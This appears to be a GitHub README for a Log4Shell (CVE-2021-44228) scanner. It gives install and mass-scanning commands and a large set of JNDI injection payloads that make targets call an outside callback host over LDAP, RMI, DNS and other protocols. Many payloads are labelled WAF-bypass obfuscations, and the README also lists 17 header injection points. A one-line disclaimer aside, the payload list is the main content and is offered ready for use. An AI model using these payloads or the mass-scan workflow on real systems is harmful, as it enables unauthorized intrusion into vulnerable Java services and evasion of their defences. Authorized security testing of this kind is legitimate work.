![Log4jScan](https://img.shields.io/badge/Log4jScan-v1.0-red?style=for-the-badge&logo=bug&logoColor=white)
![Python](https://img.shields.io/badge/Python-3.8+-blue?style=for-the-badge&logo=python&logoColor=white)
![License](https://img.shields.io/badge/License-MIT-green?style=for-the-badge)
![CVE](https://img.shields.io/badge/CVE-2021--44228-red?style=for-the-badge)
![Made By](https://img.shields.io/badge/Made%20By-b0dj0x-purple?style=for-the-badge&logo=github&logoColor=white)

<div align="center">

```
████   ███  ████    ███  ███  █   █   
█░░░█ █ ░░█ █░░░█    █░░█ ░░█  █ █ ░  
████░░█░ ░█░█░░░█░   █░░█░ ░█░  █ ░ ░ 
█░░░█ █░░ █░█░░ █░█  █░░█░░ █░░█ █ ░  
████░░ ███ ░████ ░░██ ░░ ███ ░█ ░ █   
 ░░░░ ░ ░░░ ░░░░░ ░ ░░ ░  ░░░ ░░ ░ ░  
  ░░░░   ░░░  ░░░░   ░░    ░░░  ░   ░  
```

**Log4Shell + JNDI Injection Scanner · CVE-2021-44228**

*Detect Log4Shell, test JNDI injection, obfuscated payloads, mass scanning*

[![Twitter](https://img.shields.io/badge/Twitter-b0dj0x-1DA1F2?style=flat-square&logo=twitter&logoColor=white)](https://x.com/b0dj0x)
[![GitHub](https://img.shields.io/badge/GitHub-b0dj0x-181717?style=flat-square&logo=github&logoColor=white)](https://github.com/b0dj0x)
[![Website](https://img.shields.io/badge/Website-b0dj0x.cc-00ff88?style=flat-square)](https://b0dj0x.cc)

</div>

---

## What is Log4jScan?

Log4jScan is a **Log4Shell (CVE-2021-44228) vulnerability scanner** for bug bounty hunters, pentesters, and security researchers. It tests JNDI injection via multiple headers, obfuscated payloads, and supports mass scanning.

### Features

- **30 JNDI payloads** — basic, obfuscated, WAF bypass, protocol variants
- **17 injection points** — User-Agent, Referer, X-Forwarded-For, Cookie, body fields, etc.
- **Obfuscation bypasses** — upper/lower, env/sys/block lookups, recursion, unicode
- **Callback server** — built-in HTTP listener for OOB detection
- **Mass scanning** — scan multiple targets from file with threading
- **JSON export** — full results for reports

---

## Installation

```bash
git clone https://github.com/b0dj0x/log4jscan.git
cd log4jscan
pip install -r requirements.txt
```

---

## Usage

### Single target scan
```bash
python3 log4jscan.py https://target.com
```

### With custom callback server
```bash
python3 log4jscan.py https://target.com -c your.vps.ip -p 9999
```

### Start callback server only
```bash
python3 log4jscan.py --serve -c 0.0.0.0 -p 9999
```

### Mass scan from file
```bash
python3 log4jscan.py targets.txt --mass --threads 20
```

### List all payloads
```bash
python3 log4jscan.py --list-payloads
```

### Export results
```bash
python3 log4jscan.py https://target.com --export
```

---

## JNDI Payloads

### Basic
```
${jndi:ldap://callback/token}
${jndi:rmi://callback/token}
${jndi:dns://callback/token}
${jndi:iiop://callback/token}
${jndi:ldaps://callback/token}
```

### WAF Bypass — Case Variation
```
${JNDI:ldap://callback/token}
${jNdi:ldap://callback/token}
```

### WAF Bypass — Lookups
```
${lower:j}ndi:ldap://callback/token
${upper:j}ndi:ldap://callback/token
${env:BARFOO:-j}ndi:ldap://callback/token
${sys:BARFOO:-j}ndi:ldap://callback/token
${block:j}ndi:ldap://callback/token
```

### WAF Bypass — Recursion
```
${j${::-n}${::-d}${::-i}:ldap://callback/token}
${${lower:j}ndi:ldap://callback/token}
```

### WAF Bypass — Obfuscation
```
${j${::-n}}di:ldap://callback/token
${j${lower:n}di:ldap://callback/token}
${j${upper:n}di:ldap://callback/token}
${jnd${::-i}}:ldap://callback/token
${${::-j}${::-n}${::-d}${::-i}:ldap://callback/token}
${j${env:BARFOO:-n}${env:BARFOO:-d}${env:BARFOO:-i}:ldap://callback/token}
```

### Protocol Variants
```
${jndi:ldap://callback:1389/token}
${jndi:ldap://callback:1390/token}
${jndi:ldap://callback:1391/token}
${jndi:gopher://callback/token}
```

---

## Injection Points

| Header | Method |
|--------|--------|
| User-Agent | GET |
| Referer | GET |
| X-Forwarded-For | GET |
| X-Forwarded-Host | GET |
| X-Forwarded-Server | GET |
| X-Real-IP | GET |
| X-Client-IP | GET |
| X-Custom-IP-Authorization | GET |
| Content-Type | GET |
| X-Api-Version | GET |
| X-Auth-Token | GET |
| Authorization | GET |
| Cookie | GET |
| X-Request-ID | GET |
| X-Trace-Id | GET |
| Origin | GET |
| Body fields | POST |

---

## Example Output

```
Target: https://target.com
Callback: your.vps.ip:9999
Token: 47e2bcfc2465c0a0

Scanning 1 target(s) with 30 payloads...

┌─── LOG4SHELL CALLBACK ───
│ Time:    2026-07-26 21:30:45 UTC
│ Source:  1.2.3.4
│ Method:  GET /token
│ Token:   47e2bcfc2465c0a0
│ UA:      ${jndi:ldap://your.vps.ip:9999/47e2bcfc2465c0a0}
└───────────────────────────

⚠  Log4Shell callback received! Target is VULNERABLE!
```

---

## When to Use

- **Bug Bounty** — Find Log4Shell for critical severity
- **Pentesting** — Audit Java applications for Log4j
- **Red Team** — Test JNDI injection capabilities
- **CTF** — Solve Log4Shell challenges
- **Asset Discovery** — Mass scan bug bounty programs

---

## Disclaimer

This tool is for **authorized security testing and educational purposes only**. Unauthorized access to computer systems is illegal.

---

## Author

**b0dj0x** — Bug Bounty Hunter · OSINT Researcher · Red Team

- 🌐 [b0dj0x.cc](https://b0dj0x.cc)
- 🐙 [github.com/b0dj0x](https://github.com/b0dj0x)
- 🐦 [@b0dj0x](https://x.com/b0dj0x)

---

<div align="center">

**Made with by [b0dj0x](https://b0dj0x.cc)**

</div>
